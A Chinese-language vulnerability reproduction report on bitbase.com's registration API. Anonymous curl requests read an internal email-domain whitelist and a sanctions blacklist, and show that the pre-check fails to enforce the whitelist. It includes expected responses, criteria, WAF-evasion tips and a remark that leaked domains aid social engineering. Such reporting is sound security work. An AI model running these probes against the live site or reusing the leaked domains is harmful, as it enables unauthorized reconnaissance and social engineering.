# bitbase 注册邮箱域白名单/黑名单匿名泄露 + 预检层白名单不生效

## 一句话
注册流程的“邮箱后缀白名单”和“制裁地区黑名单”都放在匿名可读接口里；更关键的是，
服务端注册预检只执行了黑名单，没有执行白名单。客户端拿白名单当前端门槛，但预检层对
任意非白名单域都返回 `allowRegister:true`。

## 前置条件
1. 目标交易所使用 `/exapi`、`/uaapi` 一类匿名用户网关。
2. 注册页存在邮箱后缀提示/校验请求（看前端 bundle 里的 `email-suffix`、`check-whitelist`）。
3. 零账号、零 Cookie、零 token。

## 复现步骤

### 1) 读允许注册的邮箱后缀
```bash
curl -sS --noproxy '*' https://www.bitbase.com/exapi/user/public/user/email-suffix
```

期望结构：
```json
{"code":200,"msg":"...","data":["@gmail.com","@outlook.com","@siristars.tech","@siristars.com","@bitbase.com","@triots.com","@exdonuts.com","@hehuo.ren","@privaterelay.ap"]}
```
共 44 条；其中若干为内部/企业域，可直接作为社工与内部系统关联线索。

### 2) 证明白名单校验接口是空壳
```bash
curl -sS --noproxy '*' -X POST \
  'https://www.bitbase.com/exapi/user/public/user/email-suffix/check-whitelist' \
  -H 'Content-Type: application/json' \
  -d '{"email":"test@zzz-nonexist-domain.tld"}'
```
响应：
```json
{"code":200,"msg":"Success.","data":{"whitelist":true,"errorMsg":null}}
```
空对象 `{}`、任意字段名、任意非白名单域都返回 `whitelist:true`。

### 3) 证明注册预检不强制白名单
```bash
# 非白名单域 -> 放行
curl -sS --noproxy '*' -X POST 'https://www.bitbase.com/uaapi/user/reg/pre-check' \
  -H 'Content-Type: application/json' \
  -d '{"userName":"a@zzz-nonexist-domain.tld","xtCountryId":1}'
# {"code":200,"data":{"allowRegister":true,"resultCode":"SUCCESS","resultMsg":"验证通过"}}

# 黑名单域 -> 拒绝（阳性对照，证明接口确实在跑校验）
curl -sS --noproxy '*' -X POST 'https://www.bitbase.com/uaapi/user/reg/pre-check' \
  -H 'Content-Type: application/json' \
  -d '{"userName":"a@chmail.ir","xtCountryId":1}'
# {"code":200,"data":{"allowRegister":false,"resultCode":"UC_SERVICE_EMAIL_NOT_SUPPORT_REGISTER"}}
```

### 4) 读制裁地区邮箱黑名单
```bash
curl -sS --noproxy '*' https://www.bitbase.com/uaapi/user/reg-disallowed
```
期望 13 条：
```json
{"code":200,"data":[{"type":"EMAIL","keyword":"chmail.ir"}, ..., {"type":"EMAIL","keyword":"naenara.com.kp"}, {"type":"EMAIL","keyword":"nauta.cu"}, {"type":"EMAIL","keyword":"enet.cu"}]}
```

## 判据
| 观察 | 结论 |
|---|---|
| `email-suffix` 200 且 data 为后缀数组 | 白名单匿名泄露 |
| `check-whitelist` 对不存在域/空对象均 `whitelist:true` | 该校验接口无实际判定 |
| `reg/pre-check` 对非白名单域 `allowRegister:true` | 预检层未强制白名单 |
| 黑名单域 `allowRegister:false` + `UC_SERVICE_EMAIL_NOT_SUPPORT_REGISTER` | 接口可达且黑名单生效（排除“接口不可达”） |
| `reg-disallowed` 200 且含 EMAIL 类型 | 制裁地区黑名单匿名泄露 |

## 失败常见原因
- **403/404**：路径前缀不同（`/exapi` vs `/uaapi` vs `/api`），从注册页前端 bundle 里取真实路径。
- **返回 HTML**：走了代理/WAF 挑战页，改 `--noproxy '*'` 并带浏览器 UA。
- **`check-whitelist` 返回 false**：说明该实例已修复/接口换实现；以 `reg/pre-check` 的对照为准。
- **`pre-check` 对非白名单域也 false**：白名单在预检已生效，本条不成立。
- **想继续验证注册**：必须单独测最终 `/v2/reg`，且使用自控邮箱、遵守授权；不要据此直接断言“任意域名可注册”。

## 影响
- 内部/企业邮箱后缀可作为内部人员与关联公司线索。
- 制裁地区黑名单暴露合规名单与关键词，属于不必要的公开面。
- 预检层白名单缺失会削弱前端注册门槛（最终注册是否强校验需另测）。